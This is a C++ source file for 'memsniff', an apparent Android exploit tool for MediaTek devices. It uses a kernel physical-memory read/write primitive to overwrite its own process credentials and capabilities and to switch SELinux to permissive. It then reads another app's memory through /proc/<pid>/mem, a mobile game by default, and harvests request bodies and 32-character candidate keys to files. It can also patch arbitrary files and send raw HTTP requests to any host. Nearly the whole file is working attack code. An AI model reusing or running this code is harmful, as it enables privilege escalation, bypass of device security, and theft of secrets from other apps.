// memsniff: cmdq cred patch (to a chosen uid, NOT 0) + selinux permissive + read /proc/<pid>/mem
// Single process, no fork/exec. All cmdq work happens BEFORE any file open, because this
// device's kernel protection kills a uid-0 task on its first open().
#include <cstdio>
#include <cstring>
#include <cstdlib>
#include <cerrno>
#include <cstdarg>
#include <cstdint>
#include <ctime>
#include <signal.h>
#include <unistd.h>
#include <fcntl.h>
#include <memory>
#include <vector>
#include <string>
#include <set>
#include <sys/syscall.h>
#include <sys/stat.h>
#include "mtk_su.hpp"

extern "C" void tls_align_touch();

static int g_log = -1;
static void LOG(const char* fmt, ...) {
    if (g_log < 0) return;
    char b[8192];
    va_list ap; va_start(ap, fmt);
    int n = vsnprintf(b, sizeof(b), fmt, ap);
    va_end(ap);
    if (n > 0) { ssize_t w = write(g_log, b, n); (void)w; fsync(g_log); }
}
static void on_sig(int sig) {
    if (g_log >= 0) { char b[64]; int n = snprintf(b, sizeof(b), "!! killed by signal %d\n", sig); ssize_t w = write(g_log, b, n); (void)w; fsync(g_log); }
    _exit(90);
}
static void install_sigs() {
    for (int s : {SIGSEGV, SIGBUS, SIGILL, SIGABRT, SIGFPE, SIGSYS, SIGTRAP}) signal(s, on_sig);
}

static uint64_t rd64v(std::vector<uint8_t>& b, size_t o){uint64_t v=0;if(o+8<=b.size())memcpy(&v,&b[o],8);return v;}
static uint32_t rd32v(std::vector<uint8_t>& b, size_t o){uint32_t v=0;if(o+4<=b.size())memcpy(&v,&b[o],4);return v;}
static bool iskptr(uint64_t v){return v>=0xffffff8000000000ULL;}
static uint64_t va_to_phys(uint64_t va){
    if(va>=0xffffffc000000000ULL) return va-0xffffffc000000000ULL+0x40000000ULL;
    return va-0xffffff8008080000ULL+0x40080000ULL;
}

// ---- fault-tolerant cmdq chunk read ----
static bool rp(MTKSu& rw, uint64_t phys, uint32_t n, std::vector<uint8_t>& out) {
    for (int t = 0; t < 25; t++) {
        usleep(12000);
        auto p = std::make_unique<std::vector<uint8_t>>();
        if (rw.read_phys_public(phys, n, p)) { out = *p; return true; }
    }
    return false;
}
static bool rp_multi(MTKSu& rw, uint64_t phys, uint32_t total, std::vector<uint8_t>& out) {
    out.clear();
    for (uint32_t off = 0; off < total; off += 0x400) {
        uint32_t n = (total - off) < 0x400 ? (total - off) : 0x400;
        std::vector<uint8_t> c;
        if (!rp(rw, phys + off, n, c)) return false;
        out.insert(out.end(), c.begin(), c.end());
    }
    return true;
}
static uint32_t proc_uid_of(int pid) {
    char p[64]; snprintf(p, sizeof(p), "/proc/%d/status", pid);
    FILE* f = fopen(p, "r");
    if (!f) return 0;
    char line[256]; uint32_t u = 0;
    while (fgets(line, sizeof(line), f)) {
        unsigned a = 0, b = 0, c = 0, d = 0;
        if (sscanf(line, "Uid: %u %u %u %u", &a, &b, &c, &d) == 4) { u = a; break; }
    }
    fclose(f);
    return u;
}

// ---- phase 1: rewrite own cred uid/gid fields to target_uid (cmdq only) ----
static bool patch_cred(MTKSu& rw, uint32_t target_uid, bool patch_cap) {
    int mypid = getpid();
    uint32_t myuid = (uint32_t)getuid();
    char mycomm[17] = {0};
    FILE* fp = fopen("/proc/self/comm", "r");
    if (fp) { fgets(mycomm, sizeof(mycomm), fp); fclose(fp); for (char* p = mycomm; *p; p++) if (*p=='\n') *p = 0; }
    LOG("self pid=%d uid=%u comm=%s target=%u\n", mypid, myuid, mycomm, target_uid);

    std::vector<uint8_t> ib;
    if (!rp_multi(rw, va_to_phys(0xffffff800936ed30ULL), 0x800, ib)) { LOG("read init_task fail\n"); return false; }

    size_t comm_off = 0;
    for (size_t o = 0; o + 8 <= ib.size(); o += 8)
        if (memcmp(&ib[o], "swapper/", 8) == 0) { comm_off = o; break; }
    LOG("comm_off=0x%zx\n", comm_off);
    if (comm_off == 0 || comm_off >= 0x800) { LOG("comm_off bad\n"); return false; }

    uint64_t head = rd64v(ib, 0x368), cur = head;
    size_t clen = strlen(mycomm);
    bool done = false;

    for (int i = 0; i < 1500 && iskptr(cur) && !done; i++) {
        uint64_t task = cur - 0x368;
        std::vector<uint8_t> pb;
        if (!rp_multi(rw, va_to_phys(task), 0x800, pb)) { LOG("task read fail i=%d\n", i); break; }
        if (memcmp(&pb[comm_off], mycomm, clen) != 0 || pb[comm_off + clen] != 0) {
            uint64_t n = rd64v(pb, 0x368); if (n == head) break; cur = n; continue;
        }
        bool pidok = false;
        for (size_t o = 0x300; o + 4 <= 0x500; o += 4)
            if (rd32v(pb, o) == (uint32_t)mypid) { pidok = true; break; }
        if (!pidok) { uint64_t n = rd64v(pb, 0x368); if (n == head) break; cur = n; continue; }

        LOG("matched task=0x%llx at i=%d\n", (unsigned long long)task, i);
        for (size_t o = 0x300; o + 8 <= comm_off; o += 8) {
            uint64_t a = rd64v(pb, o);
            if (!iskptr(a)) continue;
            std::vector<uint8_t> c;
            if (!rp(rw, va_to_phys(a), 0x48, c)) continue;
            uint32_t u0 = rd32v(c, 0);
            if (u0 == 0 || u0 >= 0x10000) continue;
            bool all = true;
            for (int k = 0; k < 8; k++) if (rd32v(c, 4 + k * 4) != myuid) { all = false; break; }
            if (!all) continue;

            uint64_t cp = va_to_phys(a);
            std::vector<uint8_t> nid(32);
            for (int k = 0; k < 8; k++) memcpy(nid.data() + k * 4, &target_uid, 4);
            auto np = std::make_unique<std::vector<uint8_t>>(nid);
            LOG("write uid=%u to 0x%llx ok=%d\n", target_uid, (unsigned long long)a,
                (int)rw.write_phys_public(cp + 4, np));
            std::vector<uint8_t> z(8, 0);
            auto zp = std::make_unique<std::vector<uint8_t>>(z);
            rw.write_phys_public(cp + 0x24, zp);
            if (patch_cap) {
                uint64_t ones = ~0ULL; std::vector<uint8_t> cs(8); memcpy(cs.data(), &ones, 8);
                for (uint64_t off : {0x28ULL, 0x30ULL, 0x38ULL, 0x40ULL}) {
                    auto v = std::make_unique<std::vector<uint8_t>>(cs);
                    rw.write_phys_public(cp + off, v);
                }
            }
            done = true;
        }
    }
    return done;
}

// ---- phase 2: selinux permissive via a guarded cmdq write (no file I/O) ----
static bool selinux_off(MTKSu& rw, uint64_t addr) {
    std::vector<uint8_t> vb;
    if (!rp(rw, va_to_phys(addr), 8, vb)) { LOG("selinux read fail @0x%llx\n", (unsigned long long)addr); return false; }
    LOG("selinux @0x%llx = %02x %02x %02x %02x\n", (unsigned long long)addr, vb[0], vb[1], vb[2], vb[3]);
    if (vb[0] != 1) { LOG("not 1, skip\n"); return false; }
    std::vector<uint8_t> z(4, 0);
    auto zp = std::make_unique<std::vector<uint8_t>>(z);
    bool ok = rw.write_phys_public(va_to_phys(addr), zp);
    std::vector<uint8_t> chk;
    if (rp(rw, va_to_phys(addr), 8, chk))
        LOG("selinux after=%02x %02x %02x %02x (write=%d)\n", chk[0], chk[1], chk[2], chk[3], (int)ok);
    return ok;
}

static int find_pid(const char* needle) {
    int best = -1;
    int self = getpid();
    for (int pid = 1; pid < 65536; pid++) {
        if (pid == self) continue;
        char p[64]; snprintf(p, sizeof(p), "/proc/%d/cmdline", pid);
        int fd = open(p, O_RDONLY);
        if (fd < 0) continue;
        char buf[512] = {0};
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n <= 0) continue;
        if (buf[n - 1] == '\0') n--;
        for (ssize_t i = 0; i < n; i++) if (buf[i] == 0) buf[i] = ' ';
        buf[n] = 0;
        if (!strcmp(buf, needle)) return pid;          // exact package cmdline wins
        if (best < 0 && strstr(buf, needle)) best = pid;
    }
    return best;
}

struct Cand { std::string s; uint64_t va; };
static bool json_shaped(const std::string& s) {
    if (s.size() < 60 || s.size() > 1400) return false;
    if (s.front() != '{' || s.back() != '}') return false;
    int q = 0, c = 0;
    for (char ch : s) { if (ch == '"') q++; else if (ch == ':') c++; }
    return q >= 8 && c >= 4;
}
static bool has_keys(const std::string& s) {
    return s.find("\"ts\"") != std::string::npos || s.find("\"sk\"") != std::string::npos ||
           s.find("\"vt\"") != std::string::npos || s.find("\"t\"") != std::string::npos ||
           s.find("time_stamp") != std::string::npos || s.find("\"ui\"") != std::string::npos ||
           s.find("\"ek\"") != std::string::npos || s.find("\"req\"") != std::string::npos;
}

// ---- needle hit recording: [u64 va][u32 len][len bytes] ----
static int g_hits_fd = -1;
static uint64_t g_hit_count = 0;
static std::set<uint64_t> g_seen_va;

static void record_hit(const uint8_t* p, size_t n, size_t at, uint64_t base) {
    if (g_hit_count >= 260) return;
    size_t s = at >= 6144 ? at - 6144 : 0;
    size_t e = (at + 9216 < n) ? at + 9216 : n;
    uint64_t va = base + s;
    if (g_seen_va.count(va)) return;
    g_seen_va.insert(va);
    if (g_hits_fd >= 0) {
        uint32_t len = (uint32_t)(e - s);
        ssize_t w1 = write(g_hits_fd, &va, 8);
        ssize_t w2 = write(g_hits_fd, &len, 4);
        ssize_t w3 = write(g_hits_fd, p + s, len);
        (void)w1; (void)w2; (void)w3;
        fsync(g_hits_fd);
    }
    g_hit_count++;
}

static std::vector<std::string> g_needles;
static void scan_needles(const uint8_t* p, size_t n, uint64_t base) {
    static const char* builtin[] = { "name=\"req\"", "name=\"e\"" };
    for (const char* nd : builtin) {
        size_t nl = strlen(nd);
        for (size_t i = 0; i + nl <= n; i++) {
            if (p[i] != (uint8_t)nd[0]) continue;
            if (memcmp(p + i, nd, nl) == 0) record_hit(p, n, i, base);
        }
    }
    for (const std::string& ns : g_needles) {
        const char* nd = ns.c_str();
        size_t nl = ns.size();
        if (nl < 4) continue;
        for (size_t i = 0; i + nl <= n; i++) {
            if (p[i] != (uint8_t)nd[0]) continue;
            if (memcmp(p + i, nd, nl) == 0) record_hit(p, n, i, base);
        }
    }
    // formatted timestamp: dddd-dd-dd, dd:dd:dd
    for (size_t i = 0; i + 20 <= n; i++) {
        if (!(p[i] >= '0' && p[i] <= '9')) continue;
        bool ok = true;
        for (int k = 0; k < 20 && ok; k++) {
            char ch = (char)p[i + k];
            switch (k) {
                case 4: case 7: ok = (ch == '-'); break;
                case 10: ok = (ch == ','); break;
                case 11: ok = (ch == ' '); break;
                case 13: case 16: ok = (ch == ':'); break;
                default: ok = (ch >= '0' && ch <= '9'); break;
            }
        }
        if (ok) record_hit(p, n, i, base);
    }
}

static void scan_buf(const uint8_t* p, size_t n, uint64_t base,
                     std::set<std::string>& seen, std::vector<Cand>& out, int maxc) {
    for (size_t i = 0; i + 2 < n && (int)out.size() < maxc; i++) {
        if (p[i] != '{') continue;
        int depth = 0; bool in_str = false, esc = false;
        size_t j = i;
        for (; j < n && j - i < 1500; j++) {
            char ch = (char)p[j];
            if (in_str) {
                if (esc) esc = false;
                else if (ch == '\\') esc = true;
                else if (ch == '"') in_str = false;
                continue;
            }
            if (ch == '"') in_str = true;
            else if (ch == '{') depth++;
            else if (ch == '}') { depth--; if (depth == 0) break; }
        }
        if (j >= n || j - i >= 1500 || depth != 0) continue;
        std::string s((const char*)p + i, j - i + 1);
        if (!json_shaped(s)) continue;
        if (!has_keys(s)) continue;          // keyword-only, keeps the list useful
        if (!seen.insert(s).second) continue;
        out.push_back({s, base + i});
    }
}

#include <sys/socket.h>
#include <netdb.h>
#include <netinet/in.h>
#include <arpa/inet.h>

// 裸 HTTP 发送：在设备上直接发请求（验证来源 IP 绑定）
static int http_raw(const char* host, int port, const char* infile, const char* outfile) {
    int fd = open(infile, O_RDONLY);
    if (fd < 0) { LOG("http: open in fail errno=%d\n", errno); return 1; }
    std::vector<uint8_t> req(1 << 20);
    ssize_t n = read(fd, req.data(), req.size());
    close(fd);
    LOG("http: req bytes=%zd\n", n);
    if (n <= 0) return 1;
    struct addrinfo hints = {0}, *res = nullptr;
    hints.ai_family = AF_INET; hints.ai_socktype = SOCK_STREAM;
    char ps[16]; snprintf(ps, sizeof(ps), "%d", port);
    if (getaddrinfo(host, ps, &hints, &res) != 0 || !res) { LOG("http: resolve fail\n"); return 1; }
    int s = socket(AF_INET, SOCK_STREAM, 0);
    if (s < 0) { LOG("http: socket fail\n"); freeaddrinfo(res); return 1; }
    if (connect(s, res->ai_addr, res->ai_addrlen) != 0) { LOG("http: connect fail errno=%d\n", errno); close(s); freeaddrinfo(res); return 1; }
    freeaddrinfo(res);
    ssize_t sent = write(s, req.data(), (size_t)n);
    LOG("http: sent=%zd\n", sent);
    std::vector<uint8_t> resp(1 << 20);
    ssize_t got = 0, total = 0;
    while ((got = read(s, resp.data() + total, resp.size() - total)) > 0) {
        total += got;
        if (total >= (ssize_t)resp.size() - 1) break;
    }
    close(s);
    LOG("http: resp bytes=%zd\n", total);
    int of = open(outfile, O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (of >= 0) { if (total > 0) { ssize_t w = write(of, resp.data(), (size_t)total); (void)w; } fsync(of); close(of); }
    std::string txt;
    for (ssize_t i = 0; i < total && txt.size() < 1200; i++) {
        uint8_t b = resp[(size_t)i];
        txt.push_back(((b >= 32 && b < 127) || b == 10) ? (char)b : '.');
    }
    LOG("RESP: %s\n", txt.c_str());
    return 0;
}

// keys_scan: 扫描目标进程 rw 内存，提取所有长度 32 的 [0-9A-Za-z] 串（候选密钥）
static int keys_scan(int pid, const char* outfile, long cap) {
    char mp[64]; snprintf(mp, sizeof(mp), "/proc/%d/maps", pid);
    FILE* f = fopen(mp, "r");
    if (!f) { LOG("keys: maps fail errno=%d\n", errno); return 1; }
    char memp[64]; snprintf(memp, sizeof(memp), "/proc/%d/mem", pid);
    int mem = -1;
    for (int i = 0; i < 30 && mem < 0; i++) { mem = open(memp, O_RDONLY); if (mem < 0) usleep(300000); }
    LOG("keys: mem=%d errno=%d\n", mem, errno);
    if (mem < 0) { fclose(f); return 1; }
    std::set<std::string> found;
    char line[512];
    std::vector<uint8_t> buf(1 << 20);
    while (fgets(line, sizeof(line), f) && (long)found.size() < cap) {
        uint64_t st = 0, en = 0; char perm[8] = {0};
        if (sscanf(line, "%llx-%llx %7s", (unsigned long long*)&st, (unsigned long long*)&en, perm) != 3) continue;
        if (perm[0] != 'r') continue;
        uint64_t sz = en - st;
        if (sz == 0 || sz > (256ULL << 20)) continue;
        for (uint64_t off = 0; off < sz; off += buf.size()) {
            size_t want = (size_t)((sz - off) < buf.size() ? (sz - off) : buf.size());
            ssize_t got = pread(mem, buf.data(), want, (off_t)(st + off));
            if (got <= 0) break;
            const uint8_t* p = buf.data();
            size_t n = (size_t)got;
            size_t i = 0;
            while (i < n) {
                uint8_t c = p[i];
                bool alnum = (c >= '0' && c <= '9') || (c >= 'a' && c <= 'z') || (c >= 'A' && c <= 'Z');
                if (!alnum) { i++; continue; }
                size_t j = i;
                while (j < n) {
                    uint8_t d = p[j];
                    bool an = (d >= '0' && d <= '9') || (d >= 'a' && d <= 'z') || (d >= 'A' && d <= 'Z');
                    if (!an) break;
                    j++;
                }
                if (j - i == 32) found.insert(std::string((const char*)p + i, 32));
                i = j + 1;
            }
            // 顺带采集请求体窗口（同一会话内，便于离线配对）
            {
                static const char nd[] = "name=\"req\"";
                size_t nl = sizeof(nd) - 1;
                for (size_t q = 0; q + nl <= n; q++) {
                    if (p[q] != (uint8_t)nd[0]) continue;
                    if (memcmp(p + q, nd, nl) == 0) record_hit(p, n, q, st + off);
                }
            }
        }
    }
    fclose(f);
    close(mem);
    LOG("keys: found=%zu\n", found.size());
    int of = open(outfile, O_WRONLY | O_CREAT | O_TRUNC, 0666);
    if (of >= 0) {
        for (const auto& s : found) { std::string l = s + "\n"; ssize_t w = write(of, l.data(), l.size()); (void)w; }
        fsync(of); close(of);
    }
    return 0;
}

int main(int argc, char** argv) {
    tls_align_touch();
    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--http") && i + 4 < argc) {
            g_log = open("/data/local/tmp/.http", O_WRONLY | O_CREAT | O_TRUNC, 0666);
            const char* host = argv[++i];
            int port = atoi(argv[++i]);
            const char* inf = argv[++i];
            const char* of = argv[++i];
            int rc = http_raw(host, port, inf, of);
            LOG("http: rc=%d\n", rc);
            if (g_log >= 0) { fsync(g_log); close(g_log); }
            return rc;
        }
    }
    for (int i = 1; i < argc; i++)
        if (!strcmp(argv[i], "--hello")) { fprintf(stderr, "hello ok pid=%d uid=%u\n", getpid(), (unsigned)getuid()); return 0; }

    g_log = open("/data/local/tmp/.sniff", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    g_hits_fd = open("/data/local/tmp/hits.bin", O_WRONLY | O_CREAT | O_TRUNC, 0666);
    install_sigs();
    LOG("=== memsniff start ===\n");

    int loops = 1, interval = 3, maxtotal = 240;
    uint32_t target_uid = 0;
    bool probe = false, no_selinux = false, patch_cap = true;
    const char* patch_path = nullptr; const char* patch_blob = nullptr; uint64_t patch_off = 0;
    const char* needles_path = nullptr;
    uint64_t senc_addr = 0xffffff800967867cULL;
    const char* needle = "com.popcap.pvz2cthdbk";

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--loops") && i + 1 < argc) loops = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--interval") && i + 1 < argc) interval = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--proc") && i + 1 < argc) needle = argv[++i];
        else if (!strcmp(argv[i], "--max") && i + 1 < argc) maxtotal = atoi(argv[++i]);
        else if (!strcmp(argv[i], "--uid") && i + 1 < argc) target_uid = (uint32_t)strtoul(argv[++i], nullptr, 0);
        else if (!strcmp(argv[i], "--addr") && i + 1 < argc) senc_addr = strtoull(argv[++i], nullptr, 16);
        else if (!strcmp(argv[i], "--probe")) probe = true;
        else if (!strcmp(argv[i], "--no-selinux")) no_selinux = true;
        else if (!strcmp(argv[i], "--no-cap")) patch_cap = false;
        else if (!strcmp(argv[i], "--patch-path") && i + 1 < argc) patch_path = argv[++i];
        else if (!strcmp(argv[i], "--patch-blob") && i + 1 < argc) patch_blob = argv[++i];
        else if (!strcmp(argv[i], "--patch-off") && i + 1 < argc) patch_off = strtoull(argv[++i], nullptr, 0);
        else if (!strcmp(argv[i], "--needles") && i + 1 < argc) needles_path = argv[++i];
    }

    for (int i = 1; i < argc; i++) {
        if (!strcmp(argv[i], "--keys") && i + 2 < argc) {
            g_log = open("/data/local/tmp/.keys", O_WRONLY | O_CREAT | O_TRUNC, 0666);
            LOG("keys mode start\n");
            auto krw = std::make_unique<MTKSu>();
            bool ready = false;
            for (int a = 0; a < 8 && !ready; a++) {
                krw = std::make_unique<MTKSu>();
                if (!krw->initialize()) { usleep(150000); continue; }
                std::vector<uint8_t> pr;
                for (int t = 0; t < 3 && !ready; t++) {
                    usleep(20000);
                    auto pp = std::make_unique<std::vector<uint8_t>>();
                    if (krw->read_phys_public(va_to_phys(0xffffff800936ed30ULL), 0x400, pp)) ready = true;
                }
                if (!ready) { krw->cleanup(); usleep(200000); }
            }
            if (!ready) { LOG("keys: cmdq unusable\n"); return 3; }
            if (!patch_cred(*krw, 10131, true)) { LOG("keys: cred fail\n"); krw->cleanup(); return 4; }
            selinux_off(*krw, 0xffffff800967867cULL);
            krw->cleanup(); krw.reset();
            int kp = -1;
            for (int t = 0; t < 600 && kp <= 0; t++) { kp = find_pid(argv[i+2]); if (kp <= 0) usleep(300000); }
            LOG("keys: pid=%d\n", kp);
            if (kp <= 0) return 5;
            int delay = (i + 3 < argc) ? atoi(argv[i+3]) : 120;
            LOG("keys: sleeping %ds for login\n", delay);
            for (int s = 0; s < delay; s++) { sleep(1); if ((s % 20) == 0) { int np = find_pid(argv[i+2]); if (np > 0 && np != kp) { LOG("keys: pid %d -> %d\n", kp, np); kp = np; } } }
            g_hits_fd = open("/data/local/tmp/hits.bin", O_WRONLY | O_CREAT | O_TRUNC, 0666);
            int rounds = (i + 4 < argc) ? atoi(argv[i+4]) : 30;
            int rc = 0;
            for (int rd = 0; rd < rounds && g_hit_count < 250; rd++) {
                rc = keys_scan(kp, argv[i+1], 400000);
                LOG("keys: round %d rc=%d hits=%llu\n", rd, rc, (unsigned long long)g_hit_count);
                if (g_hits_fd >= 0) fsync(g_hits_fd);
                sleep(4);
                int np = find_pid(argv[i+2]);
                if (np > 0 && np != kp) { LOG("keys: pid %d -> %d\n", kp, np); kp = np; }
            }
            LOG("keys: hits=%llu\n", (unsigned long long)g_hit_count);
            if (g_hits_fd >= 0) { fsync(g_hits_fd); close(g_hits_fd); }
            LOG("keys: rc=%d\n", rc);
            if (g_log >= 0) { fsync(g_log); close(g_log); }
            return rc;
        }
    }
    if (needles_path) {
        FILE* nf = fopen(needles_path, "r");
        char nl[512];
        if (nf) { while (fgets(nl, sizeof(nl), nf)) { for (char* q = nl; *q; q++) if (*q==10||*q==13) *q=0; if (strlen(nl) >= 4) g_needles.push_back(std::string(nl)); } fclose(nf); }
        LOG("needles loaded=%zu\n", g_needles.size());
    }
    { int fd = open("/proc/self/attr/current", O_RDONLY);
      if (fd >= 0) { char b[128]={0}; ssize_t n=read(fd,b,127); close(fd); if(n>0) LOG("domain=%s\n", b); } }

    // pid + its uid are resolved as the original user, before any cred change
    int gpid = find_pid(needle);
    uint32_t guid_actual = gpid > 0 ? proc_uid_of(gpid) : 0;
    LOG("target pid=%d uid=%u\n", gpid, guid_actual);
    if (target_uid == 0 && gpid > 0 && !probe) target_uid = guid_actual;  // match the game's uid by default

    auto rw = std::make_unique<MTKSu>();
    if (!rw->initialize()) { LOG("MTKSu init fail\n"); return 2; }
    if (!patch_cred(*rw, target_uid, patch_cap)) { LOG("cred patch FAIL\n"); rw->cleanup(); return 3; }
    if (!no_selinux) selinux_off(*rw, senc_addr);
    if (patch_path) {
        int bf = open(patch_blob, O_RDONLY);
        LOG("patch: open blob=%d errno=%d\n", bf, errno);
        std::vector<uint8_t> blob(1 << 20);
        ssize_t got = bf >= 0 ? read(bf, blob.data(), blob.size()) : -1;
        if (bf >= 0) close(bf);
        LOG("patch: blob bytes=%zd\n", got);
        if (got > 0) {
            int tf = open(patch_path, O_RDWR);
            LOG("patch: open target=%d errno=%d\n", tf, errno);
            if (tf >= 0) {
                off_t seeked = lseek(tf, (off_t)patch_off, SEEK_SET);
                ssize_t wr = write(tf, blob.data(), (size_t)got);
                fsync(tf);
                LOG("patch: seek=%lld write=%zd errno=%d\n", (long long)seeked, wr, errno);
                lseek(tf, (off_t)patch_off, SEEK_SET);
                char vb[64] = {0};
                ssize_t rr = read(tf, vb, 40);
                LOG("patch: verify(%zd)=%.40s\n", rr, vb);
                close(tf);
            }
        }
    }
    rw->cleanup(); rw.reset();
    LOG("--- cmdq phase done, uid now=%u ---\n", (unsigned)getuid());

    if (probe) {
        LOG("P1 stat /data/data\n");
        struct stat st; int r = stat("/data/data", &st);
        LOG("P1 r=%d errno=%d\n", r, errno);
        LOG("P2 open /data/local/tmp/_t.txt\n");
        int t = open("/data/local/tmp/_t.txt", O_WRONLY|O_CREAT|O_TRUNC, 0666);
        LOG("P2 t=%d errno=%d\n", t, errno);
        if (t >= 0) close(t);
        LOG("P3 open /system/build.prop\n");
        int b = open("/system/build.prop", O_RDONLY);
        LOG("P3 b=%d errno=%d\n", b, errno);
        if (b >= 0) close(b);
        LOG("P4 open /proc/self/status\n");
        int ps = open("/proc/self/status", O_RDONLY);
        LOG("P4 ps=%d errno=%d\n", ps, errno);
        if (ps >= 0) close(ps);
        LOG("P5 open /proc/<game>/mem\n");
        if (gpid > 0) {
            char mp[64]; snprintf(mp, sizeof(mp), "/proc/%d/mem", gpid);
            int pm = open(mp, O_RDONLY);
            LOG("P5 pm=%d errno=%d\n", pm, errno);
            if (pm >= 0) close(pm);
        }
        LOG("P6 probe finished\n");
        return 0;
    }

    if (getuid() != target_uid) { LOG("uid mismatch, abort\n"); return 4; }

    int pid = gpid, mem = -1, scans = 0;
    std::set<std::string> seen;
    time_t t0 = time(nullptr);

    while (scans < loops) {
        if ((int)(time(nullptr) - t0) > maxtotal) { LOG("time limit hit\n"); break; }
        // re-validate the handle every round; the game may restart mid-scan
        if (mem >= 0 && pid > 0) {
            char chk[64]; snprintf(chk, sizeof(chk), "/proc/%d/stat", pid);
            if (access(chk, F_OK) != 0) { LOG("pid %d gone\n", pid); close(mem); mem = -1; pid = -1; }
        }
        if (mem < 0) {
            int np = find_pid(needle);
            if (np <= 0) { usleep(400000); continue; }
            pid = np;
            char p2[64]; snprintf(p2, sizeof(p2), "/proc/%d/mem", pid);
            mem = open(p2, O_RDONLY);
            LOG("open mem pid=%d fd=%d errno=%d\n", pid, mem, errno);
            if (mem < 0) { sleep(1); continue; }
        }

        char mp[64]; snprintf(mp, sizeof(mp), "/proc/%d/maps", pid);
        FILE* f = fopen(mp, "r");
        if (!f) { LOG("open maps fail errno=%d pid=%d\n", errno, pid); close(mem); mem = -1; pid = -1; sleep(1); continue; }

        std::vector<Cand> all;
        char line[512];
        std::vector<uint8_t> buf(1 << 20);
        uint64_t total_bytes = 0;
        while (fgets(line, sizeof(line), f)) {
            uint64_t st = 0, en = 0; char perm[8] = {0};
            if (sscanf(line, "%llx-%llx %7s", (unsigned long long*)&st, (unsigned long long*)&en, perm) != 3) continue;
            if (perm[0] != 'r' || perm[1] != 'w') continue;
            uint64_t sz = en - st;
            if (sz == 0 || sz > (256ULL << 20)) continue;
            for (uint64_t off = 0; off < sz; off += buf.size()) {
                size_t want = (size_t)((sz - off) < buf.size() ? (sz - off) : buf.size());
                ssize_t got = pread(mem, buf.data(), want, (off_t)(st + off));
                if (got <= 0) break;
                total_bytes += (uint64_t)got;
                scan_buf(buf.data(), (size_t)got, st + off, seen, all, 80);
                scan_needles(buf.data(), (size_t)got, st + off);
            }
        }
        fclose(f);

        int nk = 0;
        LOG("--- scan %d: bytes=%llu cands=%zu hits=%llu ---\n", scans, (unsigned long long)total_bytes, all.size(), (unsigned long long)g_hit_count);
        for (auto& c : all) {
            if (!has_keys(c.s)) continue;
            LOG("[K%d] va=0x%llx len=%zu\n%s\n", nk, (unsigned long long)c.va, c.s.size(), c.s.c_str());
            nk++;
            if (nk >= 60) break;
        }
        if (nk == 0) {
            int ng = 0;
            for (auto& c : all) {
                LOG("[G%d] va=0x%llx len=%zu\n%.400s\n", ng, (unsigned long long)c.va, c.s.size(), c.s.c_str());
                if (++ng >= 8) break;
            }
        }
        scans++;
        if (scans < loops) sleep(interval);
    }

    if (mem >= 0) close(mem);
    LOG("=== memsniff done ===\n");
    if (g_log >= 0) { fsync(g_log); close(g_log); }
    return 0;
}
